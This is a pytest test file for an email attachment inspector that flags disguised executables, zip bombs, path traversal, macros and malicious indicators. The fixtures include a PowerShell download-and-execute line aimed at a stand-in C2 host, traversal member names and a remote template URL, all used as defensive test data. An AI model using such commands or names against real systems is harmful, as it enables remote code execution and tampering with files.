import io
import json
import os
import subprocess
import sys
import time
import zipfile
from pathlib import Path

import pytest

from config.settings import Settings
from config.user_config import UserConfig
from database.repository import Repository
from engine.attachment_inspector import InspectLimits, extract_iocs, inspect_archive
from engine.inspect_runner import minimal_env, run_in_process, run_isolated, validate_result
from engine.sandbox import worker_python
from engine.inspection import inspect_message, inspection_findings
from engine.pipeline import analyze_eml
from tests.builders import make
from tests.pdf_fixtures import MINIMAL as MINIMAL_PDF

ROOT = Path(__file__).resolve().parent.parent
MZ = b"MZ\x90\x00fake-pe-body"


def zbytes(members, compression=zipfile.ZIP_DEFLATED):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression) as z:
        for name, data in members:
            z.writestr(name, data)
    return buf.getvalue()


def members(result):
    return {m["path"]: m for m in result["members"]}


def rules_of(result):
    return {f.rule_id for f in inspection_findings({"attachment:1": {**result, "filename": "x.pdf", "attachment_sha256": "a" * 64}})}


# ----------------------------------------------------------------- listing
def test_benign_archive_is_listed_with_hashes_and_no_alarms():
    import hashlib
    z = zbytes([("readme.txt", "Meeting notes"), ("pics/logo.png", b"\x89PNG\r\n\x1a\n" + b"\x00" * 20), ("doc.pdf", MINIMAL_PDF)])
    r = inspect_archive(z)
    m = members(r)
    assert r["status"] == "inspected" and r["flags"] == [] and set(m) == {"readme.txt", "pics/logo.png", "doc.pdf"}
    assert m["readme.txt"]["sha256"] == hashlib.sha256(b"Meeting notes").hexdigest()
    assert m["pics/logo.png"]["detected_type"] == "png" and m["doc.pdf"]["detected_type"] == "pdf"
    assert rules_of(r) == set()


def test_names_that_lie_are_caught_the_dont_trust_your_eyes_case():
    z = zbytes([("photo.jpg", MZ), ("notes.txt", "plain"), ("data.csv", "a,b\n1,2"), ("report.docx", b"PK\x03\x04" + b"\x00" * 30),
                ("wide.txt", "hello".encode("utf-16"))])
    r = inspect_archive(z)
    m = members(r)
    assert "type_mismatch" in m["photo.jpg"]["flags"] and "executable_or_script" in m["photo.jpg"]["flags"]
    for ok in ("notes.txt", "data.csv", "report.docx", "wide.txt"):
        assert "type_mismatch" not in m[ok]["flags"], ok
    assert {"INS-003", "INS-004"} <= rules_of(r)


def test_executables_and_scripts_by_content_and_by_extension():
    z = zbytes([("setup.exe", MZ), ("run.js", "var a = 1;"), ("t.lnk", b"L\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 20), ("ok.txt", "fine")])
    m = members(inspect_archive(z))
    assert all("executable_or_script" in m[n]["flags"] for n in ("setup.exe", "run.js", "t.lnk"))
    assert "executable_or_script" not in m["ok.txt"]["flags"]


def test_script_markers_and_indicators_from_text():
    txt = ("$c = New-Object System.Net.WebClient; IEX $c.DownloadString('http://c2.evil.example/gate.php?id=1')\n"
           "ping 8.8.4.4; ignore 10.0.0.1 and 192.168.1.1; mail me at ops@evil.example; WScript.Shell; see puzzle.zip")
    r = inspect_archive(zbytes([("a.ps1", txt)]))
    m = members(r)["a.ps1"]
    assert {"invoke-expression", "download call"} <= set(m["script_markers"])
    assert r["iocs"]["urls"] == ["http://c2.evil.example/gate.php?id=1"] and r["iocs"]["ips"] == ["8.8.4.4"]
    assert "evil.example" in r["iocs"]["domains"] and "wscript.shell" not in r["iocs"]["domains"]
    assert r["iocs"]["emails"] == ["ops@evil.example"] and "INS-006" in rules_of(r)


def test_ioc_extraction_ignores_filenames_com_classes_and_private_ips():
    got = extract_iocs("puzzle.zip WScript.Shell System.Net.WebClient report.pdf 10.1.2.3 http://203.0.113.9/x beacon.example.com",
                       {"puzzle.zip", "report.pdf"})
    assert got["domains"] == ["example.com"] and got["ips"] == [] and got["urls"] == ["http://203.0.113.9/x"]


def test_pdf_member_uris_are_extracted():
    r = inspect_archive(zbytes([("a.pdf", b"%PDF-1.4 /Type /Action /URI (http://evil.example/p) /JavaScript")]))
    assert r["iocs"]["urls"] == ["http://evil.example/p"]
    assert "pdf_javascript" in members(r)["a.pdf"]["content_flags"]


# -------------------------------------------------------------- office docs
def test_office_remote_template_and_macro_project():
    rels = ('<Relationships><Relationship Id="rId1" Type="x/attachedTemplate" Target="http://evil.example/t.dotm" '
            'TargetMode="External"/><Relationship Id="rId2" Target="styles.xml"/></Relationships>')
    z = zbytes([("[Content_Types].xml", "<Types/>"), ("word/_rels/document.xml.rels", rels), ("word/vbaProject.bin", b"\xd0\xcf\x11\xe0 VBA")])
    r = inspect_archive(z)
    m = members(r)
    assert m["word/_rels/document.xml.rels"]["external_targets"] == ["http://evil.example/t.dotm"]
    assert "vba_project" in m["word/vbaProject.bin"]["flags"]
    assert {"INS-005", "INS-008"} <= rules_of(r) and "http://evil.example/t.dotm" in r["iocs"]["urls"]


# ---------------------------------------------------------- hostile archives
def test_decompression_bomb_is_flagged_and_not_decompressed():
    z = zbytes([("bomb.bin", b"\x00" * 40_000_000), ("note.txt", "hi")])
    assert len(z) < 200_000                                          # tiny on the wire
    t = time.time()
    r = inspect_archive(z)
    assert time.time() - t < 3 and "bomb_risk" in r["flags"] and "INS-001" in rules_of(r)
    assert r["archive"]["bytes_read"] < 50_000                       # only a small sample was ever decompressed
    m = members(r)
    assert m["bomb.bin"]["read"] == "sample" and m["bomb.bin"]["sha256"] is None and m["note.txt"]["read"] == "full"


def test_total_read_budget_stops_reading():
    z = zbytes([(f"f{i}.bin", os.urandom(300_000)) for i in range(10)])          # incompressible: low ratio, so not "bomb-like"
    r = inspect_archive(z, limits=InspectLimits(max_total_read=1_000_000))
    assert r["status"] == "partial" and r["archive"]["bytes_read"] <= 1_000_000 and any("budget" in n for n in r["notes"])


def test_path_traversal_and_absolute_names():
    z = zbytes([("../../evil.txt", "x"), ("/etc/cron.d/job", "x"), ("C:\\Windows\\x.dll", MZ), ("ok/a.txt", "x")])
    r = inspect_archive(z)
    flags = {m["path"]: m["flags"] for m in r["members"]}
    assert "path_traversal" in flags["../../evil.txt"] and "absolute_path" in flags["/etc/cron.d/job"]
    assert any("absolute_path" in f for f in flags.values()) and "path_traversal" not in flags["ok/a.txt"]
    assert "INS-002" in rules_of(r)


def test_direction_override_in_member_name_is_visible():
    r = inspect_archive(zbytes([("invoice\u202egnp.exe", MZ)]))
    assert "\u202e" not in r["members"][0]["path"] and "\\u202e" in r["members"][0]["path"]
    assert "bidi_override" in r["members"][0]["flags"]


def mark_first_encrypted(data: bytes) -> bytes:
    b = bytearray(data)
    b[b.find(b"PK\x03\x04") + 6] |= 1
    b[b.find(b"PK\x01\x02") + 8] |= 1
    return bytes(b)


def test_encrypted_members_are_not_read_and_are_reported_as_unavailable():
    r = inspect_archive(mark_first_encrypted(zbytes([("secret.docx", "top secret payload"), ("b.txt", "visible")])))
    m = members(r)
    assert m["secret.docx"]["read"] == "encrypted" and m["secret.docx"]["sha256"] is None and m["b.txt"]["read"] == "full"
    assert r["archive"]["encrypted_members"] == 1
    from engine.findings import EvidenceStatus
    ff = inspection_findings({"attachment:1": {**r, "filename": "x", "attachment_sha256": "a" * 64}})
    enc = [f for f in ff if f.rule_id == "INS-007"][0]
    assert enc.evidence_status == EvidenceStatus.UNAVAILABLE


def test_nested_archives_are_followed_to_the_depth_limit_and_no_further():
    z3 = zbytes([("deep.exe", MZ)])
    z2 = zbytes([("level3.zip", z3)])
    z1 = zbytes([("level2.zip", z2)])
    outer = zbytes([("level1.zip", z1)])
    r = inspect_archive(outer, limits=InspectLimits(max_depth=2))
    paths = set(members(r))
    assert "level1.zip!/level2.zip!/level3.zip" in paths and not any("deep.exe" in p for p in paths)   # stopped at depth 2
    assert r["status"] == "partial" and any("depth limit" in n for n in r["notes"])
    r2 = inspect_archive(outer, limits=InspectLimits(max_depth=3))
    assert any(p.endswith("deep.exe") for p in members(r2)) and "INS-003" in rules_of(r2)


def test_many_members_and_time_budget_mark_the_result_partial():
    z = zbytes([(f"f{i}.txt", "x") for i in range(120)])
    r = inspect_archive(z, limits=InspectLimits(max_members=50))
    assert r["status"] == "partial" and r["archive"]["members"] == 50 and "many_members" in r["flags"]
    r = inspect_archive(z, limits=InspectLimits(budget_seconds=0.0))
    assert r["status"] == "partial" and any("time budget" in n for n in r["notes"])


def test_listing_is_capped_but_counted():
    z = zbytes([(f"f{i}.txt", "x") for i in range(40)])
    r = inspect_archive(z, limits=InspectLimits(max_listed=10))
    assert len(r["members"]) == 10 and r["members_omitted"] == 30


@pytest.mark.parametrize("data", [b"", b"PK\x03\x04garbage", b"not a zip at all", zbytes([("a.txt", "x" * 1000)])[:60]])
def test_garbage_and_truncated_input_fails_safely(data):
    r = inspect_archive(data)
    assert r["status"] == "failed" and r["notes"] and r["members"] == []
    assert "INS-009" in rules_of(r)                                  # reported as unknown, never as clean


def test_corrupt_member_is_reported_not_fatal():
    z = bytearray(zbytes([("a.txt", "A" * 500), ("b.txt", "fine")]))
    i = z.find(b"AAAA")
    z[i:i + 4] = b"ZZZZ"                                             # break the CRC of the first member
    r = inspect_archive(bytes(z))
    assert r["status"] in ("inspected", "partial") and members(r)["b.txt"]["read"] == "full"
    assert members(r)["a.txt"]["read"].startswith("unreadable") or members(r)["a.txt"]["sha256"]


# ------------------------------------------------------------- the isolation
def test_isolated_run_matches_in_process_result():
    z = zbytes([("a.txt", "see http://c2.evil.example/x"), ("p.jpg", MZ)])
    iso = run_isolated(z, "x.pdf")
    assert iso.pop("isolation").startswith("separate process")
    assert iso == run_in_process(z, "x.pdf") and iso["status"] == "inspected"


def test_hung_inspector_is_killed_at_the_timeout():
    t = time.time()
    r = run_isolated(b"x", "x", InspectLimits(timeout_seconds=1.0), cmd=[worker_python()[0], "-c", "import time; time.sleep(60)"])
    assert r["status"] == "timeout" and time.time() - t < 8


@pytest.mark.parametrize("code,expect", [
    ("import sys; sys.exit(3)", "exited abnormally"),
    ("print('this is not json')", "unreadable"),
    ("print('x' * 5_000_000)", "too much data"),
    ("print('[1,2,3]')", "unexpected result"),
    ("print('{\"status\": \"owned\"}')", "not confirmed"),             # no isolation report: discarded
    ("print('{\"sandbox\": {\"platform\": \"posix\", \"rlimits\": {}}, \"result\": {}}')", "not confirmed"),
])
def test_misbehaving_worker_output_is_rejected(code, expect):
    r = run_isolated(b"x", "x", cmd=[worker_python()[0], "-c", code])
    assert r["status"] == "failed" and expect in r["notes"][0]


def test_untrusted_worker_output_is_rebuilt_with_bounds():
    evil = {"status": "inspected", "notes": ["n" * 5000] * 50, "flags": ["f"] * 500,
            "members": [{"path": "p" * 10_000, "size": "huge", "sha256": "short", "flags": "notalist", "script_markers": [1, 2]}, "junk", None],
            "iocs": {"urls": ["u" * 9000] * 1000, "ips": "x"}, "archive": {"members": 3, "evil": {"nested": 1}}}
    out = validate_result(evil, InspectLimits())
    assert len(out["notes"]) == 20 and all(len(n) <= 300 for n in out["notes"]) and len(out["flags"]) == 30
    assert len(out["members"]) == 1 and len(out["members"][0]["path"]) == 300 and out["members"][0]["size"] == 0
    assert out["members"][0]["sha256"] is None and out["members"][0]["flags"] == []
    assert len(out["iocs"]["urls"]) == 100 and all(len(u) <= 500 for u in out["iocs"]["urls"]) and out["iocs"]["ips"] == []
    assert out["archive"] == {"members": 3}


def test_child_environment_carries_no_secrets(monkeypatch):
    monkeypatch.setenv("PHISHTRIAGE_API_KEY", "SECRET")
    monkeypatch.setenv("OTX_KEY", "SECRET")
    monkeypatch.setenv("HTTPS_PROXY", "http://user:pw@proxy")
    env = minimal_env()
    assert not any("SECRET" in v or "pw@" in v for v in env.values())
    assert set(env) <= {"SYSTEMROOT", "SYSTEMDRIVE", "WINDIR", "PATH", "TEMP", "TMP", "LANG", "LC_ALL", "PYTHONIOENCODING",
                        "PYTHONDONTWRITEBYTECODE"}


@pytest.mark.skipif(os.name != "posix", reason="OS resource limits are POSIX-only")
def test_worker_cannot_create_files_on_posix(tmp_path):
    code = (f"import sys; sys.path.insert(0, r'{ROOT}'); from engine.sandbox import apply_rlimits\n"
            "applied = apply_rlimits(10, 2_000_000_000)\n"
            f"try:\n    open(r'{tmp_path / 'x.bin'}', 'wb').write(b'a' * 1000)\n    print('WROTE')\nexcept OSError:\n    print('BLOCKED')\n")
    out = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, timeout=30)
    assert "BLOCKED" in out.stdout and not (tmp_path / "x.bin").exists() or (tmp_path / "x.bin").stat().st_size == 0


# --------------------------------------------------- pipeline and reporting
def disguised_zip_email(extra_members=()):
    z = zbytes([("readme.txt", "UNIQUE-PAYLOAD-MARKER-XYZ see http://c2.evil.example/gate.php?id=SECRETTOKEN and 8.8.4.4"),
                ("photo.jpg", MZ), *extra_members])
    return make([("From", "Bill <billjobs@microapple.example>"), ("To", "victim@corp.example"), ("Subject", "Puzzle"),
                 ("Reply-To", "x@pashter.example")], body="Solve the puzzle.",
                attachments=[(z, "application", "pdf", "Statement_Q3.pdf")]), z


def analyse(settings, repo, raw, enabled=True):
    return analyze_eml(raw, "lab.eml", settings, repo, user_config=UserConfig(inspect_attachments=enabled), isolate_inspection=False)


def test_inspection_is_off_by_default_and_keeps_no_payloads(settings, repo):
    raw, _ = disguised_zip_email()
    from engine.email_parser import parse_eml
    assert all(a.data == b"" for a in parse_eml(raw).attachments)             # parser default keeps nothing
    res = analyze_eml(raw, "lab.eml", settings, repo, user_config=UserConfig())
    assert res.report["inspection"] == {"enabled": False, "results": {}}
    assert not any(f["rule_id"].startswith("INS-") for f in res.report["findings"])


def test_enabled_inspection_adds_findings_raises_score_and_stores_no_content(settings, repo):
    raw, z = disguised_zip_email()
    off = analyse(settings, repo, raw, enabled=False).report["assessment"]["risk_score"]
    res = analyse(settings, repo, raw)
    r = res.report
    ins = r["inspection"]["results"]["attachment:1"]
    assert r["inspection"]["enabled"] and ins["status"] == "inspected" and ins["filename"] == "Statement_Q3.pdf"
    ids_ = {f["rule_id"] for f in r["findings"]}
    assert {"INS-003", "INS-004", "ATT-002"} <= ids_ and r["assessment"]["risk_score"] > off
    blob = json.dumps(r)
    assert "UNIQUE-PAYLOAD-MARKER-XYZ" not in blob                         # contents are never persisted
    assert all(a.data == b"" for a in res.parsed.attachments)               # payload bytes dropped after inspection
    import hashlib
    assert hashlib.sha256(MZ).hexdigest() in blob                           # but hashes and indicators are kept


def test_indicators_inside_attachments_are_searchable_in_history(settings, repo):
    raw, _ = disguised_zip_email()
    res = analyse(settings, repo, raw)
    assert [i.reference for i in repo.list("c2.evil.example")] == [res.reference]
    assert [i.reference for i in repo.list("8.8.4.4")] == [res.reference]


def test_unsupported_and_oversized_attachments_are_skipped_with_a_reason(settings, repo):
    raw = make([("From", "a@example.org"), ("Subject", "x")], body="x",
               attachments=[(b"\x89PNG\r\n\x1a\n" + b"\x00" * 40, "image", "png", "a.png")])
    res = analyse(settings, repo, raw)
    r = res.report["inspection"]["results"]["attachment:1"]
    assert r["status"] == "skipped" and "not supported" in r["notes"][0]
    big = zbytes([("a.txt", "x")]) + b"\x00" * 200
    from config.settings import Limits
    s2 = Settings(data_dir=settings.data_dir, limits=Limits(inspect_max_bytes=100))
    raw2 = make([("From", "a@example.org"), ("Subject", "x")], body="x", attachments=[(big, "application", "zip", "b.zip")])
    r2 = analyze_eml(raw2, "b.eml", s2, repo, user_config=UserConfig(inspect_attachments=True), isolate_inspection=False)
    assert "too large" in r2.report["inspection"]["results"]["attachment:1"]["notes"][0]


def test_failed_inspection_is_unknown_not_clean_and_does_not_break_analysis(settings, repo):
    raw, _ = disguised_zip_email()
    from engine.inspect_runner import failed
    res = analyze_eml(raw, "lab.eml", settings, repo, user_config=UserConfig(inspect_attachments=True),
                      isolate_inspection=False)
    parsed_raw, _ = disguised_zip_email()
    from engine.email_parser import parse_eml
    parsed = parse_eml(parsed_raw, keep_payloads=True)
    results = inspect_message(parsed, runner=lambda *a, **k: failed("timeout", "stopped"))
    ff = inspection_findings(results)
    assert [f.rule_id for f in ff] == ["INS-009"] and ff[0].evidence_status.value == "inconclusive"
    assert res.report["assessment"]["status"] == "assessed"


def test_real_isolated_pipeline_run(settings, repo):
    raw, _ = disguised_zip_email()
    res = analyze_eml(raw, "lab.eml", settings, repo, user_config=UserConfig(inspect_attachments=True))   # real subprocess
    assert res.report["inspection"]["results"]["attachment:1"]["status"] == "inspected"
    assert "INS-003" in {f["rule_id"] for f in res.report["findings"]}


def test_decompression_bomb_attachment_does_not_hang_the_pipeline(settings, repo):
    z = zbytes([("bomb.bin", b"\x00" * 40_000_000)])
    raw = make([("From", "a@example.org"), ("Subject", "x")], body="x", attachments=[(z, "application", "pdf", "p.pdf")])
    t = time.time()
    res = analyze_eml(raw, "b.eml", settings, repo, user_config=UserConfig(inspect_attachments=True))
    assert time.time() - t < 15 and "INS-001" in {f["rule_id"] for f in res.report["findings"]}


def test_exports_defang_and_redact_inside_attachment_indicators(settings, repo):
    from reports.exports import export_json, export_pdf
    from pypdf import PdfReader
    raw, _ = disguised_zip_email()
    res = analyse(settings, repo, raw)
    pdf = export_pdf(repo, settings, res.reference)
    text = "".join("".join(p.extract_text().split()) for p in PdfReader(str(pdf)).pages)
    assert "Attachmentcontents" in text and "hxxp://c2[.]evil[.]example" in text and "http://c2.evil.example" not in text
    red = export_json(repo, settings, res.reference, redacted=True).read_text()
    assert "SECRETTOKEN" not in red and "c2.evil.example" in red and "[redacted]" in red


def test_enrichment_plan_uses_indicators_found_inside_the_attachment(settings, repo):
    from integrations.manager import build_plan
    from tests.fakes import ScriptedProvider
    raw, _ = disguised_zip_email()
    res = analyse(settings, repo, raw)
    report = repo.get_by_reference(res.reference)
    p = {"s": ScriptedProvider(name="s")}
    plan = build_plan(report, UserConfig(), p)
    sent = {(i.indicator_type, i.indicator) for i in plan.items}
    import hashlib
    assert ("ip", "8.8.4.4") in sent and ("domain", "evil.example") in sent
    assert ("file_hash", hashlib.sha256(MZ).hexdigest()) in sent           # the executable inside the zip
    assert not any(t == "url" for t, _ in sent)                            # URLs still need explicit approval
    assert any(s["type"] == "url" and "not approved" in s["reason"] for s in plan.skipped)
    withurls = build_plan(report, UserConfig(), p, send_urls=True)
    assert any(i.indicator_type == "url" and "SECRETTOKEN" in i.indicator for i in withurls.items)
